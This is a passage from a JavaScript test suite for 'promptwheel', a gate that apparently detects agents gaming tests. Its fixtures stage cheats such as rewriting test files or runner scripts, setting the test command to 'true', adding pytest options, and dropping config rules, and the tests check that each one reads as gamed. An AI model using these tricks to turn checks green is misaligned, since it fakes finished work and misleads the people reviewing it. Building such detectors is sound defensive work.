  for (const opts of [{ repo: d, base: '0000000000000000000000000000000000000000' }, { repo: d }, { repo: nonRepo }]) {
    let err = null; try { check(opts); } catch (e) { err = e; }
    assert.ok(err && err.name === 'ConfigError' && err.exitCode === 64, `${JSON.stringify(opts)} -> ${err && err.message}`);
  }
  rmSync(d, { recursive: true, force: true }); rmSync(nonRepo, { recursive: true, force: true });
});

// ------------------------------------- review 5: the apply-failure path through the real gate, and --allow over it
test('gaming: a source-only patch git cannot apply reads INCONCLUSIVE through the real gate (exit 3), and --allow clears it to PASS', () => {
  // `golden` is a symlink at base; its own change is non-source (the golden pattern), so the source slice
  // only CREATES golden/x.js, beneath the base worktree's symlink, and git apply refuses on both attempts
  // ("beyond a symbolic link"). The test-only edit greens the suite, so there is a win to re-prove.
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'node --test calc.test.mjs 2>&1', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a + b;\n');   // BUG
  writeFileSync(join(d, 'calc.test.mjs'), CALC(2));
  mkdirSync(join(d, 'fixtures')); writeFileSync(join(d, 'fixtures', 'data.txt'), 'data\n');
  symlinkSync('fixtures', join(d, 'golden'));
  commitAll(d, 'base: red, golden is a symlink to fixtures');
  writeFileSync(join(d, 'calc.test.mjs'), CALC(8));                               // the test-only "win"
  unlinkSync(join(d, 'golden')); mkdirSync(join(d, 'golden')); writeFileSync(join(d, 'golden', 'x.js'), 'export const x = 1;\n');
  commitAll(d, 'edit the test; materialize golden');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.metrics[0].unprovable, true, JSON.stringify(r.metrics));
  assert.equal(r.metrics[0].gamed, null);
  assert.equal(r.verdict, 'inconclusive');
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  const cli = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(cli.code, 3, cli.out); assert.match(cli.out, /INCONCLUSIVE/i);
  // the declared override covers exactly this uncertainty: 0.7.9 left it with no way to pass
  const a = check({ repo: d, base: 'HEAD~1', head: 'HEAD', allow: 'expectation was wrong' });
  assert.equal(a.verdict, 'pass', JSON.stringify(a));
  assert.deepEqual(a.allowed.cleared, ['tests_pass']); assert.equal(a.allowed.reason, 'expectation was wrong');
  assert.equal(a.metrics[0].unprovable, false); assert.equal(a.metrics[0].allowed, true);
  assert.equal(conformsToContract(a).ok, true, conformsToContract(a).errors.join('; '));
  const cliA = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--allow', 'expectation was wrong']);
  assert.equal(cliA.code, 0, cliA.out); assert.match(cliA.out, /allowed: tests_pass/);
  // unprovable:false is only a conforming shape when a declared override produced it
  const stripped = JSON.parse(JSON.stringify(a)); delete stripped.metrics[0].allowed;
  assert.equal(conformsToContract(stripped).ok, false);
  assert.match(conformsToContract(stripped).errors.join('; '), /allowed must be true/);
  rmSync(d, { recursive: true, force: true });
});

// ------------------------------------------- review 5: an unknown flag exits 64 on every command
test('cli: an unknown flag is a usage error (64) on every command, never silently ignored; --help after a command is help', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  for (const argv of [['run', '--bogus-flag', '--no-record'], ['init', '--preset', 'antihack', '--forced'], ['lock', '--nope']]) {
    const r = pw(d, argv);
    assert.equal(r.code, 64, `${argv.join(' ')} -> ${r.out}`);
    assert.match(r.out, /unknown flag --/, argv.join(' ')); assert.match(r.out, /promptwheel --help/);
    assert.doesNotMatch(r.out, /at .*promptwheel\.mjs:\d+/, 'no stack trace');
  }
  let r = pw(d, ['run', '--help']);
  assert.equal(r.code, 0, r.out); assert.match(r.out, /promptwheel run/);
  // the documented flags still work, with and without values
  r = pw(d, ['run', '--working', '--no-record', '--json', '--no-detect-gaming', '--repeat', '1']);
  assert.equal(r.code, 0, r.out); assert.equal(JSON.parse(r.out).verdict, 'pass');
  r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record', '--allow', 'a reason', '--markdown']);
  assert.equal(r.code, 0, r.out);
  r = pw(d, ['init', '--list']);
  assert.equal(r.code, 0, r.out); assert.match(r.out, /supply-chain/);
  rmSync(d, { recursive: true, force: true });
});

test('cli: a flag with a missing or unusable value is a usage error (64, one line), never a verdict', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'b\n'); commitAll(d, 'head');   // two commits: a bare `run` has something to compare
  const bad = [['run', '--repeat', 'abc'], ['run', '--repeat', '1.5'], ['run', '--repeat', '-2'], ['run', '--repeat'], ['run', '--allow'], ['run', '--allow', '   '], ['run', '--allow', ''],
    ['run', '--allow', '--json'], ['run', '--base'], ['run', '--head'], ['run', '--base', '--head', 'HEAD'], ['run', '--head', ' '], ['init', '--force', '--preset']];
  for (const argv of bad) {
    const r = pw(d, [...argv]);
    assert.equal(r.code, 64, `${argv.join(' ')} -> ${r.out}`);
    assert.match(r.out, /^promptwheel (run|init): --(repeat|allow|base|head|preset) needs /, argv.join(' '));
    assert.equal(r.out.trim().split('\n').length, 1, `one line: ${r.out}`);
  }
  assert.match(pw(d, ['run', '--repeat', 'abc']).out, /--repeat needs a whole number, 1 or more \(got "abc"\)/);
  assert.match(pw(d, ['run', '--allow']).out, /--allow needs a reason/);
  assert.match(pw(d, ['run', '--base']).out, /--base needs a ref/);
  const ok = pw(d, ['run', '--working', '--repeat', '2', '--allow', 'a reason', '--json']);   // good values still run
  assert.equal(ok.code, 0, ok.out); assert.equal(JSON.parse(ok.out).repeat, 2);
  const empty = pw(d, ['run', '--base', '', '--head', 'HEAD', '--json']);   // the Action passes an empty base outside a pull request: the default ref
  assert.equal(empty.code, 0, empty.out); assert.notEqual(JSON.parse(empty.out).base, JSON.parse(empty.out).head);
  rmSync(d, { recursive: true, force: true });
});

// ------------------------------------------- 0.8.0: the smaller surface
// improve and insights were in this list from 0.8.0 until the wheel was put back (see the end of this file)
test('cli: the removed commands and presets are usage errors (64), never a verdict; the kept presets remain', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  for (const cmd of ['guards', 'conformance']) {
    const r = pw(d, [cmd]);
    assert.equal(r.code, 64, `${cmd} -> ${r.out}`); assert.match(r.out, new RegExp(`unknown command: ${cmd}`));
  }
  const listed = pw(d, ['init', '--list']).out.split('\n').filter((l) => l.startsWith('  ')).map((l) => l.trim().split(/\s+/)[0]);
  assert.deepEqual(listed.sort(), ['antihack', 'no-ai-tells', 'supply-chain']);
  for (const preset of ['tests-pass', 'lint', 'bundle-size', 'security', 'llm-eval', 'security-antihack']) {
    const r = pw(d, ['init', '--preset', preset, '--force']);
    assert.equal(r.code, 64, `${preset} -> ${r.out}`); assert.match(r.out, /unknown preset/);
  }
  rmSync(d, { recursive: true, force: true });
});

test('run: --no-record stays accepted (Sawbuck passes it on every check) and no run writes a record', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'fix');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']).code, 0);
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json']).code, 0);
  assert.equal(existsSync(join(d, '.promptwheel')), false);
  rmSync(d, { recursive: true, force: true });
});

// ------------------------------------------- review 5: the plugin's versions agree
test('plugin: the plugin version matches the marketplace entry', () => {
  const root = join(dirname(ENGINE), '..');
  const plugin = JSON.parse(readFileSync(join(root, 'plugins/promptwheel/.claude-plugin/plugin.json'), 'utf8'));
  const market = JSON.parse(readFileSync(join(root, '.claude-plugin/marketplace.json'), 'utf8'));
  assert.equal(market.plugins.find((x) => x.name === 'promptwheel').version, plugin.version, 'plugin.json and marketplace.json agree on the version');
});

// ------------------------------------------------------ review 4: check({ repo }) from a subdirectory
test('check: a repo path that names a subdirectory gates at the repository root', () => {
  const d = tmpRepo([TODOS]);
  mkdirSync(join(d, 'packages', 'api'), { recursive: true });
  writeFileSync(join(d, 'packages', 'api', 'app.js'), 'a // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'packages', 'api', 'app.js'), 'a\n');
  const r = check({ repo: join(d, 'packages', 'api'), working: true });
  assert.equal(r.verdict, 'pass', JSON.stringify(r.metrics));
  assert.equal(r.metrics[0].name, 'todos', 'the ROOT config was used, not an auto-config of the subdir');
  assert.equal(existsSync(join(d, 'packages', 'api', '.promptwheel')), false, 'nothing is written in the subdir');
  rmSync(d, { recursive: true, force: true });
});

// -------------------------------------------- review 4: one patched worktree re-proves every improved metric
test('gaming: two improved metrics beside a moved goalpost are re-proven in ONE source-only checkout (setup runs 3 times, not 4); with no goalpost moved there is no such checkout (2 times)', () => {
  const log = join(mkdtempSync(join(tmpdir(), 'pw-setups-')), 'setups.log');
  const d = tmpRepo([
    TODOS,
    { name: 'fixme', cmd: 'grep -rn FIXME . --include=*.js 2>/dev/null | wc -l', extract: 'number', direction: 'down', guard: true },
  ]);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  cfg.setup = `echo setup >> ${JSON.stringify(log)}`;
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify(cfg));
  const earned = () => {
    const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
    assert.equal(r.verdict, 'pass', JSON.stringify(r.metrics));
    for (const m of r.metrics) { assert.equal(m.status, 'improved', m.name); assert.equal(m.gamed, false, m.name); assert.equal(m.retained, 1, m.name); }
    const setups = readFileSync(log, 'utf8').split('\n').filter(Boolean).length; writeFileSync(log, '');
    return setups;
  };
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // FIXME\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); writeFileSync(join(d, 'app.test.js'), '// a test file\n'); commitAll(d, 'fix both, and add a test file');
  assert.equal(earned(), 3, 'base + head + ONE source-only checkout');
  writeFileSync(join(d, 'app.js'), 'a\nb\nc // TODO\nd // FIXME\n'); commitAll(d, 'two more');
  writeFileSync(join(d, 'app.js'), 'a\nb\nc\nd\n'); commitAll(d, 'fix both again, in the source alone');
  assert.equal(earned(), 2, 'base + head: with no goalpost moved the head tree is the source-only tree');
  rmSync(d, { recursive: true, force: true }); rmSync(dirname(log), { recursive: true, force: true });
});

// ------------------------------------------- launch audit 2026-11-04: holes found by running the published packages
const repoWith = (files) => {
  const d = mkdtempSync(join(tmpdir(), 'pw-hole-'));
  const g = (a) => execFileSync('git', a, { cwd: d, stdio: 'ignore' });
  g(['init', '-q']); g(['config', 'user.email', 'a@b.c']); g(['config', 'user.name', 'a']);
  for (const [f, c] of Object.entries(files)) { mkdirSync(join(d, dirname(f)), { recursive: true }); writeFileSync(join(d, f), c); }
  commitAll(d, 'base'); return d;
};
const NODE_TEST = (body) => `require('node:test').test('t', () => require('node:assert').equal(${body}))\n`;
const js = (test) => ({ 'package.json': JSON.stringify({ name: 'a', scripts: { test } }), 'src/a.js': 'exports.f = () => 1\n', 'test/a.test.js': NODE_TEST("require('../src/a.js').f(), 2") });
const gateRun = (d, extra = []) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json', ...extra]); return { code: r.code, rep: JSON.parse(r.out) }; };
const cfgOf = (cmd) => JSON.stringify({ repeat: 1, metrics: [{ name: 'tests_pass', cmd, extract: 'exit', direction: 'pass', guard: true }] });

// Found setting up a bench on public agent runs whose workspaces keep a script-style test.py (proof-bench/rival-set,
// 2026-11-12): the file rule knew test.js, test.go, test.rb, test_*.py and *_test.py, and not a Python file named
// test.py or tests.py. Django writes a tests.py into every app, so a win from editing one read as earned.
// The name alone cannot decide it: Jinja keeps production code in src/jinja2/tests.py (its template tests, with
// functions named test_odd and test_even). So the file's own imports decide.
const SAME_NUMBER = 'test "$(sed -n \'s/^RESULT = //p\' "$1")" = "$(sed -n \'s/^EXPECT = //p\' "$2")"\n';
// a gamed verdict prints a line after the JSON, so the report is cut out of the output (reportOf), not parsed whole
const gateRead = (d) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']); return { code: r.code, rep: reportOf(r.out) }; };
test('a Python tests.py that imports a test framework is test-side: a win from editing it reads gamed, the real fix reads earned; a production module named tests.py stays source', () => {
  const app = () => repoWith({ 'promptwheel.config.json': cfgOf('sh check.sh polls/calc.py polls/tests.py'), 'check.sh': SAME_NUMBER,
    'polls/calc.py': 'RESULT = 0\n', 'polls/tests.py': 'from django.test import TestCase\nEXPECT = 4\n' });
  let d = app();
  writeFileSync(join(d, 'polls/tests.py'), 'from django.test import TestCase\nEXPECT = 0\n'); writeFileSync(join(d, 'polls/calc.py'), 'RESULT = 0\n# looked at\n'); commitAll(d, 'make it green');
  let r = gateRead(d); assert.equal(r.rep.verdict, 'gamed', JSON.stringify(r.rep.metrics)); assert.equal(r.code, 2);
  d = app(); writeFileSync(join(d, 'polls/calc.py'), 'RESULT = 4\n'); commitAll(d, 'fix');
  r = gateRead(d); assert.equal(r.rep.verdict, 'pass', 'the honest fix in the same layout');
  // the import can arrive in the same change: a file that becomes a test module is one
  d = repoWith({ 'promptwheel.config.json': cfgOf('sh check.sh calc.py test.py'), 'check.sh': SAME_NUMBER, 'calc.py': 'RESULT = 0\n', 'test.py': 'EXPECT = 4\n' });
  writeFileSync(join(d, 'test.py'), 'import unittest\nEXPECT = 0\n'); writeFileSync(join(d, 'calc.py'), 'RESULT = 0\n# looked at\n'); commitAll(d, 'make it green');
  r = gateRead(d); assert.equal(r.rep.verdict, 'gamed');
  // production code named tests.py: no test framework imported, so a fix inside it is a source fix
  d = repoWith({ 'promptwheel.config.json': cfgOf('sh check.sh src/pkg/tests.py spec.txt'), 'check.sh': SAME_NUMBER,
    'src/pkg/tests.py': 'import operator\ndef test_odd(value):\n    return value % 2 == 1\nRESULT = 0\n', 'spec.txt': 'EXPECT = 4\n' });
  writeFileSync(join(d, 'src/pkg/tests.py'), 'import operator\ndef test_odd(value):\n    return value % 2 == 1\nRESULT = 4\n'); commitAll(d, 'fix');
  r = gateRead(d); assert.equal(r.rep.verdict, 'pass', JSON.stringify(r.rep.metrics));
});

test('a runner script the test command runs, named like one (test.sh, run-tests.sh, runtests.py), is test-side; a script with another name stays source', () => {
  const RUNNER = '[ "$(cat app.txt)" = "answer=2" ]\n';
  const base = (cmd, name) => repoWith({ 'promptwheel.config.json': cfgOf(cmd), [name]: RUNNER, 'app.txt': 'answer=1\n' });
  // the cheat edits only the runner
  let d = base('sh test.sh', 'test.sh');
  writeFileSync(join(d, 'test.sh'), '[ "$(cat app.txt)" = "answer=1" ]\n'); commitAll(d, 'make it green');
  let r = gateRead(d); assert.equal(r.rep.verdict, 'gamed', JSON.stringify(r.rep.metrics));
  // the runner and a source file, with ./ in the command
  d = base('bash ./scripts/run-tests.sh', 'scripts/run-tests.sh');
  writeFileSync(join(d, 'scripts/run-tests.sh'), 'exit 0\n'); writeFileSync(join(d, 'app.txt'), 'answer=1\nmore\n'); commitAll(d, 'make it green');
  r = gateRead(d); assert.equal(r.rep.verdict, 'gamed');
  // the honest fix
  d = base('sh test.sh', 'test.sh'); writeFileSync(join(d, 'app.txt'), 'answer=2\n'); commitAll(d, 'fix');
  r = gateRead(d); assert.equal(r.rep.verdict, 'pass');
  // through npm: the config says `npm test`, and package.json names the runner
  d = repoWith({ 'promptwheel.config.json': cfgOf('npm test --silent'), 'package.json': JSON.stringify({ name: 'a', scripts: { test: 'sh ./run-tests.sh' } }), 'run-tests.sh': RUNNER, 'app.txt': 'answer=1\n' });
  writeFileSync(join(d, 'run-tests.sh'), 'exit 0\n'); commitAll(d, 'make it green');
  r = gateRead(d); assert.equal(r.rep.verdict, 'gamed');
  // a program that checks itself is not a runner: the command runs it, its name does not say test, a fix in it is earned
  d = repoWith({ 'promptwheel.config.json': cfgOf('sh tool.sh --self-check'), 'tool.sh': 'exit 1\n' });
  writeFileSync(join(d, 'tool.sh'), 'exit 0\n'); commitAll(d, 'fix');
  r = gateRead(d); assert.equal(r.rep.verdict, 'pass', JSON.stringify(r.rep.metrics));
});

test('a test command edited in package.json cannot carry a win; a real source fix still does', () => {
  let d = repoWith({ ...js('node --test'), 'promptwheel.config.json': cfgOf('npm test --silent') });
  const pkg = JSON.parse(readFileSync(join(d, 'package.json'), 'utf8'));
  writeFileSync(join(d, 'package.json'), JSON.stringify({ ...pkg, scripts: { test: 'true' } })); commitAll(d, 'cheat');
  assert.equal(gateRun(d).rep.verdict, 'gamed');
  d = repoWith({ ...js('node --test'), 'promptwheel.config.json': cfgOf('npm test --silent') });
  const p2 = JSON.parse(readFileSync(join(d, 'package.json'), 'utf8'));
  writeFileSync(join(d, 'package.json'), JSON.stringify({ ...p2, dependencies: {} }));
  writeFileSync(join(d, 'src/a.js'), 'exports.f = () => 2\n'); commitAll(d, 'real fix, package.json edited too');
  assert.equal(gateRun(d).rep.verdict, 'pass');
});

test('pytest options in pyproject.toml cannot carry a win', () => {
  const py = { 'pyproject.toml': '[project]\nname = "a"\n\n[tool.x]\ny = 1\n', 'promptwheel.config.json': cfgOf("sh -c 'grep -q skipall pyproject.toml'") };
  const d = repoWith(py);
  writeFileSync(join(d, 'pyproject.toml'), '[project]\nname = "a"\n\n[tool.pytest.ini_options]\naddopts = "skipall"\n\n[tool.x]\ny = 1\n'); commitAll(d, 'cheat');
  assert.equal(gateRun(d).rep.verdict, 'gamed');
});

test('moving a file out of a protected path touches that path', () => {
  const d = repoWith({ 'src/auth/login.js': 'x\n', 'promptwheel.config.json': JSON.stringify({ ...JSON.parse(cfgOf('true')), mandates: [{ name: 'auth', paths: ['src/auth/**'], reason: 'auth' }] }) });
  execFileSync('git', ['mv', 'src/auth/login.js', 'src/login.js'], { cwd: d }); commitAll(d, 'move');
  const r = gateRun(d); assert.equal(r.code, 1); assert.ok(r.rep.mandates.some((m) => m.name === 'auth'));
});

test('the preset freezes the contract: weakening it alone fails, a person lifts it with --allow, a trailer cannot', () => {
  const d = repoWith({ 'package.json': JSON.stringify({ name: 'a' }) });
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'sign');
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  writeFileSync(f, JSON.stringify({ ...c, mandates: [] }, null, 2)); commitAll(d, 'drop the rules\n\nPromptwheel-Allow: because');
  assert.equal(gateRun(d).code, 1, 'a trailer does not lift it');
  assert.equal(gateRun(d, ['--allow', 'a person retired these']).code, 0);
});

test('a green held by test edits gets a note, not a verdict; an honest fix gets neither', () => {
  const pass = { 'package.json': JSON.stringify({ name: 'a', scripts: { test: 'node --test' } }), 'src/a.js': 'exports.f = () => 2\n', 'test/a.test.js': NODE_TEST("require('../src/a.js').f(), 2"), 'promptwheel.config.json': cfgOf('npm test --silent') };
  let d = repoWith(pass);
  writeFileSync(join(d, 'src/a.js'), 'exports.f = () => 3\n'); writeFileSync(join(d, 'test/a.test.js'), NODE_TEST('1, 1')); commitAll(d, 'break it, neuter the test');
  let r = gateRun(d); assert.equal(r.rep.verdict, 'pass'); assert.equal(r.rep.metrics[0].heldByTestEdit, true);
  d = repoWith(pass);
  writeFileSync(join(d, 'src/a.js'), 'exports.f = () => 2 // same\n'); writeFileSync(join(d, 'test/a.test.js'), NODE_TEST("require('../src/a.js').f(), 2") + '// more\n'); commitAll(d, 'honest');
  r = gateRun(d); assert.equal(r.rep.metrics[0].heldByTestEdit, undefined);
});

test('deriveVerdict: a tripwire moving is not a win over a test that never ran', () => {
  assert.equal(deriveVerdict([{ name: 't', guard: true, ok: true, status: 'unchanged', inert: true }, { name: 'c', guard: true, ok: true, status: 'improved', tripwire: true }]), 'inconclusive');
});

test('a report guard tells you and does not fail; a plain message says what changed', () => {
  const d = repoWith({ 'package.json': JSON.stringify({ name: 'a' }) });
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'sign');
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  writeFileSync(f, JSON.stringify({ ...c, mandates: c.mandates.filter((m) => m.name !== 'contract-frozen'), metrics: c.metrics.map((m) => (m.name === 'dependency_entries' ? { ...m, report: true } : m)) }, null, 2)); commitAll(d, 'report mode');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', dependencies: { ms: '2.1.3' } })); commitAll(d, 'dep');
  const r = gateRun(d);
  const dep = r.rep.metrics.find((m) => m.name === 'dependency_entries');
  assert.equal(dep.noted, true); assert.equal(dep.status, 'regressed');
  assert.ok(r.rep.explained.some((x) => x.what === 'a new dependency' && x.noted));
});
test('a report flag does not soften a guard that is not marked', () => {
  const d = repoWith({ 'package.json': JSON.stringify({ name: 'a' }) });
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'sign');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', scripts: { postinstall: 'x' } })); commitAll(d, 'script');
  const r = gateRun(d); assert.equal(r.code, 1); assert.ok(r.rep.explained.some((x) => x.what === 'a new install script'));
});
test('approval on a PR: the newest comment from someone with write access; never a bot or a drive-by', () => {
  const c = (body, assoc = 'OWNER', type = 'User', login = 'pat') => ({ body, author_association: assoc, user: { type, login } });
  assert.equal(allowFromComments([]), '');
  assert.equal(allowFromComments([c('looks fine')]), '');
  assert.equal(allowFromComments([c('sawbuck-allow: x', 'NONE')]), '', 'a stranger');
  assert.equal(allowFromComments([c('sawbuck-allow: x', 'OWNER', 'Bot')]), '', 'a bot');
  assert.equal(allowFromComments([c('sawbuck-allow:   ')]), '', 'no reason');
  assert.equal(allowFromComments([c('sawbuck-allow: old'), c('nice\nsawbuck-allow: added ms for parsing')]), 'added ms for parsing (approved by pat)');
});

// ---------------------------------------------------- 0.8.1: claims the audit checked against the code
const SHGUARD = { name: 'tests_pass', cmd: 'sh check.sh', extract: 'exit', direction: 'pass', guard: true };
// a repo whose guard runs check.sh; `head` rewrites the config and check.sh in one commit
function swapRepo({ baseExit, headExit, headCmd, viaExtends = false }) {
  const d = mkdtempSync(join(tmpdir(), 'pw-swap-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  const write = (cmd) => {
    const metrics = [{ ...SHGUARD, cmd }];
    if (viaExtends) {
      writeFileSync(join(d, 'base.json'), JSON.stringify({ metrics }));
      writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: './base.json' }));
    } else writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics }));
  };
  write(SHGUARD.cmd); writeFileSync(join(d, 'check.sh'), `exit ${baseExit}\n`); commitAll(d, 'base');
  write(headCmd); writeFileSync(join(d, 'check.sh'), `exit ${headExit}\n`); commitAll(d, 'head');
  return d;
}
test('gate integrity: pointing a guard at another command to hide a regression reads GAMED, directly or through extends', () => {
  for (const viaExtends of [false, true]) {
    const d = swapRepo({ baseExit: 0, headExit: 1, headCmd: 'true', viaExtends });
    const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json']);
    assert.equal(r.code, 2, `extends=${viaExtends}: ${r.out}`);
    const rep = reportOf(r.out);
    assert.equal(rep.gate.changed, true, 'the command is part of the gate fingerprint');
    assert.ok(rep.gate.weakened.some((w) => w.name === 'tests_pass' && w.change === 'guard-edited'), JSON.stringify(rep.gate));
    assert.equal(conformsToContract(rep).ok, true, conformsToContract(rep).errors.join('; '));
    { const o = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']).out; assert.match(o, /GAMED, the check was weakened: the guard "tests_pass" was edited/); assert.doesNotMatch(o, /goalpost/i, 'the old word is gone (0.8.28)'); }
    const a = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--allow', 'the old command was wrong']);
    assert.equal(a.code, 0, a.out); assert.ok(reportOf(a.out).allowed.cleared.includes('gate'));
    rmSync(d, { recursive: true, force: true });
  }
});
test('gate integrity: a red guard turned green by swapping its command reads GAMED; an honest swap is only a gate change', () => {
  let d = swapRepo({ baseExit: 1, headExit: 1, headCmd: 'true' });
  let r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json']);
  assert.equal(r.code, 2, r.out);
  rmSync(d, { recursive: true, force: true });
  d = swapRepo({ baseExit: 0, headExit: 0, headCmd: 'sh ./check.sh' });
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json']);
  assert.equal(r.code, 0, r.out);
  const rep = reportOf(r.out);
  assert.equal(rep.gate.changed, true); assert.equal(rep.gate.weakened, undefined);
  rmSync(d, { recursive: true, force: true });
});

test('gate integrity: replacing the placeholder test command init writes is setup, not gaming', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-placeholder-'));
  const g = (...x) => execFileSync('git', x, { cwd: d, encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'], env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_AUTHOR_NAME: 'a', GIT_AUTHOR_EMAIL: 'a@b.c', GIT_COMMITTER_NAME: 'a', GIT_COMMITTER_EMAIL: 'a@b.c' } });
  g('init', '-q'); writeFileSync(join(d, 'app.py'), 'x = 1\n'); g('add', '-A'); g('commit', '-qm', 'base');
  assert.equal(pw(d, ['init']).code, 0);
  const cfgPath = join(d, 'promptwheel.config.json');
  const cfg = JSON.parse(readFileSync(cfgPath, 'utf8'));
  const ph = cfg.metrics.find((m) => /set your test command/.test(m.cmd));
  assert.ok(ph && ph.guard === true, 'init wrote the placeholder guard');
  g('add', '-A'); g('commit', '-qm', 'init');
  ph.cmd = 'true && echo 1'; writeFileSync(cfgPath, JSON.stringify(cfg, null, 2));
  g('add', '-A'); g('commit', '-qm', 'set the real test command');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json', '--no-auto']);
  const rep = reportOf(r.out);
  assert.notEqual(rep.verdict, 'gamed', r.out);
  assert.equal(rep.gate.changed, true); assert.equal(rep.gate.weakened, undefined);
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------- a change is judged by the gate that was in force before it
const TESTS_PASS = { name: 'tests_pass', cmd: 'node app.test.js', extract: 'exit', direction: 'pass', guard: true };
const GOOD_SRC = 'module.exports = { add: (a, b) => a + b };\n', BAD_SRC = 'module.exports = { add: (a, b) => a - b };\n';
const HONEST_TEST = "require('assert').strictEqual(require('./src').add(2, 3), 5);\n";
const RIGGED_TEST = "require('assert').strictEqual(require('./src').add(2, 3), -1);\n";
const cfgFile = (d, cfg) => writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, ...cfg }));
const lastChange = (d) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--json']); return { ...r, rep: r.code === 64 ? null : reportOf(r.out) }; };
// a repo with a source file and an honest test: `cfg` null leaves it with no config (zero-config runs `npm test`)
function srcRepo(src, cfg) {
  const d = bareRepo();
  if (cfg) cfgFile(d, cfg);
  else writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'zc', scripts: { test: 'node app.test.js' } }));
  writeFileSync(join(d, 'src.js'), src); writeFileSync(join(d, 'app.test.js'), HONEST_TEST);
  commitAll(d, 'base');
  return d;
}
test('first config: a config added with tests_pass set to `true` while the source breaks reads GAMED', () => {
  const d = srcRepo(GOOD_SRC, null);
  cfgFile(d, { metrics: [{ ...TESTS_PASS, cmd: 'true' }] });
  writeFileSync(join(d, 'src.js'), BAD_SRC); commitAll(d, 'add a config and break the source');
  const r = lastChange(d);
  assert.equal(r.code, 2, r.out);
  assert.ok(r.rep.gate.weakened.some((w) => w.name === 'tests_pass' && w.change === 'guard-edited' && w.status === 'regressed'), JSON.stringify(r.rep.gate));
  assert.equal(r.rep.gate.fingerprint.base, null, 'there was no config file at base');
  assert.equal(conformsToContract(r.rep).ok, true, conformsToContract(r.rep).errors.join('; '));
  rmSync(d, { recursive: true, force: true });
});
test('first config: one that keeps the detected test command, or replaces the placeholder, passes', () => {
  let d = srcRepo(GOOD_SRC, null);                       // `init` keeps the detected command
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  assert.equal(JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics[0].cmd, 'npm test --silent');
  commitAll(d, 'init');
  let r = lastChange(d);
  assert.equal(r.code, 0, r.out); assert.equal(r.rep.gate.weakened, undefined, JSON.stringify(r.rep.gate));
  writeFileSync(join(d, 'src.js'), BAD_SRC); commitAll(d, 'break the source');   // and the config it wrote still guards
  assert.equal(lastChange(d).code, 1);
  rmSync(d, { recursive: true, force: true });
  d = bareRepo();                                         // nothing to detect at base: the zero-config gate was the placeholder
  writeFileSync(join(d, 'src.js'), GOOD_SRC); writeFileSync(join(d, 'app.test.js'), HONEST_TEST); commitAll(d, 'base');
  cfgFile(d, { metrics: [TESTS_PASS] }); commitAll(d, 'set the test command');
  r = lastChange(d);
  assert.equal(r.code, 0, r.out); assert.equal(r.rep.gate.weakened, undefined, JSON.stringify(r.rep.gate));
  rmSync(d, { recursive: true, force: true });
  d = bareRepo();                                         // the placeholder measured nothing, so its (absent) setup is no baseline either:
  writeFileSync(join(d, 'src.js'), BAD_SRC);              // a first config with the setup the suite needs, and a real fix, in one change
